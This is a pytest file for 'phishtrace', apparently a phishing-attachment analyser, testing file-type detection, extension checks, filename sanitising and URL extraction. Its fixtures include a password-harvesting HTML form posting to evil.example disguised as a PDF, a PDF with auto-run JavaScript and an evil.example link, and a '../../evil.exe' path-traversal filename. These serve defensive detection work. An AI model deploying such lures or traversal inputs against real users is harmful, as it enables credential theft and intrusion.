"""Tests for file type detection and attachment orchestration."""

from __future__ import annotations

import io
import zipfile

from phishtrace.attachments import (
    analyse_attachment,
    analyse_attachments,
    check_double_extension,
    check_risky_extension,
    check_type_mismatch,
    encrypted_attachments,
    safe_filename,
)
from phishtrace.config import load_config
from phishtrace.filetype import detect_type
from phishtrace.parser import RawAttachment


def _zip_bytes(names: dict[str, bytes]) -> bytes:
    stream = io.BytesIO()
    with zipfile.ZipFile(stream, "w") as archive:
        for name, payload in names.items():
            archive.writestr(name, payload)
    return stream.getvalue()


def _raw(
    filename: str, payload: bytes, declared: str = "application/octet-stream"
) -> RawAttachment:
    return RawAttachment(
        filename=filename,
        declared_type=declared,
        payload=payload,
        source=f"attachment:{filename}",
    )


def test_detect_type_pdf_pe_html_and_text():
    assert detect_type(b"%PDF-1.7\n") == "pdf"
    assert detect_type(b"MZ" + b"\x00" * 64) == "pe"
    assert detect_type(b"<!DOCTYPE html><html></html>") == "html"
    assert detect_type(b"hello world") == "text"
    assert detect_type(b"") == "empty"


def test_detect_docx_by_zip_internal_paths():
    payload = _zip_bytes({"word/document.xml": b"<w:document/>"})
    assert detect_type(payload) == "docx"


def test_extension_helpers():
    config = load_config()
    assert check_double_extension("invoice.pdf.exe", config) is True
    assert check_double_extension("invoice.exe", config) is False
    assert check_risky_extension("script.js", config) is True
    assert check_risky_extension("notes.txt", config) is False
    assert check_type_mismatch("statement.pdf", "html") is True
    assert check_type_mismatch("statement.pdf", "pdf") is False
    assert check_type_mismatch("unknown.bin", "html") is False


def test_safe_filename_strips_paths():
    assert safe_filename("../../evil.exe") == "evil.exe"
    assert safe_filename("C:\\temp\\invoice.pdf") == "invoice.pdf"


def test_analyse_double_extension_attachment():
    config = load_config()
    info = analyse_attachment(_raw("invoice.pdf.exe", b"MZ" + b"\x00" * 128), config)
    assert info.detected_type == "pe"
    assert "double_extension" in info.flags
    assert "risky_type" in info.flags
    assert len(info.sha256) == 64
    assert info.size == 130


def test_analyse_html_disguised_as_pdf():
    config = load_config()
    html = (
        b"<html><body><form action='https://evil.example/'>"
        b"<input type='password'></form></body></html>"
    )
    info = analyse_attachment(_raw("statement.pdf", html), config)
    assert info.detected_type == "html"
    assert "type_mismatch" in info.flags
    assert info.details["html"]["password_form"] is True


def test_analyse_pdf_attachment():
    config = load_config()
    payload = b"%PDF-1.4\n/OpenAction /JavaScript /URI (https://evil.example/x)\n%%EOF"
    info = analyse_attachment(_raw("scan.pdf", payload), config)
    assert info.detected_type == "pdf"
    assert "pdf_active" in info.flags
    assert info.details["pdf"]["uris"] == ["https://evil.example/x"]


def test_analyse_attachments_aggregates_urls():
    config = load_config()
    raws = [
        _raw("scan.pdf", b"%PDF-1.4\n/URI (https://evil.example/a)\n%%EOF"),
        _raw(
            "statement.pdf",
            b"<html><form action='https://evil.example/b'><input type='password'></form></html>",
        ),
    ]
    result = analyse_attachments(raws, config)
    assert len(result["attachments"]) == 2
    assert "https://evil.example/a" in result["extracted_urls"]
    assert "https://evil.example/b" in result["extracted_urls"]


def test_encrypted_attachments_helper():
    config = load_config()
    import pyzipper

    stream = io.BytesIO()
    with pyzipper.AESZipFile(
        stream, "w", compression=pyzipper.ZIP_DEFLATED, encryption=pyzipper.WZ_AES
    ) as archive:
        archive.setpassword(b"1234")
        archive.writestr("secret.txt", b"harmless sample")
    payload = stream.getvalue()

    info = analyse_attachment(_raw("secure.zip", payload), config)
    assert "encrypted" in info.flags
    assert encrypted_attachments([info]) == [info]


def test_uninspected_attachment_is_still_hashed():
    config = load_config()
    raw = _raw("big.bin", b"MZ" + b"\x00" * 20)
    raw.inspect = False
    info = analyse_attachment(raw, config)
    assert info.detected_type == "pe"
    assert info.details["skipped"].startswith("attachment exceeds")
    assert len(info.sha256) == 64
